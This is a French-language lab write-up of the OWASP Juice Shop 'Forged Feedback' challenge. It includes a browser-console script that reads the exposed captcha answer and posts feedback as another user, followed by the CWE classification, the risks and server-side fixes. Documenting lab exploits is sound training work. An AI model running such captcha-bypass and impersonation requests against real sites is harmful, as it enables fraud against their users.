# Forged Feedback

## 1) Méthodologie :

### Etapes suivies :

1- En ouvrant les outils développeur (F12) et en regardant l'onglet Network, on peut observer comment le captcha est récupéré via l'endpoint :
```txt
/rest/captcha/
```

2- Dans la réponse de cet endpoint, on récupère directement la **réponse du captcha** en clair (champs `captchaId` et `answer`). Le captcha ne protège donc rien puisque la réponse est exposée côté client.

![login page](images/captcha_answer.png)

3- On ouvre la console du navigateur (F12) et on exécute le script suivant pour poster un feedback au nom d'un autre utilisateur :
```javascript
fetch('/rest/captcha/')
  .then(r => r.json())
  .then(captchaData => {
    const { captchaId, answer } = captchaData;

    return fetch('/api/Feedbacks/', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        captchaId: captchaId,
        captcha: answer,
        comment: "Posted by Jim",
        rating: 5,
        userId: 4
      })
    });
  })
  .then(r => r.json())
  .catch(e => {});
```

Le script fonctionne de la manière suivante :
- On récupère d'abord le captcha et sa réponse via `/rest/captcha/`
- On envoie ensuite une requête POST à `/api/Feedbacks/` avec la réponse du captcha
- Le `userId: 4` permet de poster le feedback au nom d'un autre utilisateur (ici Jim)
- Aucune vérification n'est faite côté serveur pour s'assurer que le userId correspond à l'utilisateur connecté

4- Cela va ensuite nous afficher le challenge réussi dans la page du Juice Shop

### Tools used :

- Console du navigateur, API REST

## 2) Vulnerabilities :

### Name :

- Broken Access Control (CWE-284)
- Captcha côté client (CWE-602)

### Composants affectés :

- Endpoint de feedback (/api/Feedbacks/)

- Endpoint du captcha (/rest/captcha/) qui expose la réponse en clair

- Absence de vérification du userId côté serveur

### Criticité :

- Élevée

## 3) Risques :

Cette vulnérabilité permet à un attaquant de poster des feedbacks au nom de n'importe quel utilisateur et de contourner le captcha

Les impacts possibles incluent :

- Usurpation d'identité via de faux feedbacks

- Atteinte à la réputation d'autres utilisateurs

- Contournement complet du captcha censé protéger contre l'automatisation

## 4) Actions :

- Vérifier côté serveur que le userId correspond à l'utilisateur authentifié

- Ne pas exposer la réponse du captcha dans la réponse API

- Valider le captcha côté serveur sans envoyer la réponse au client
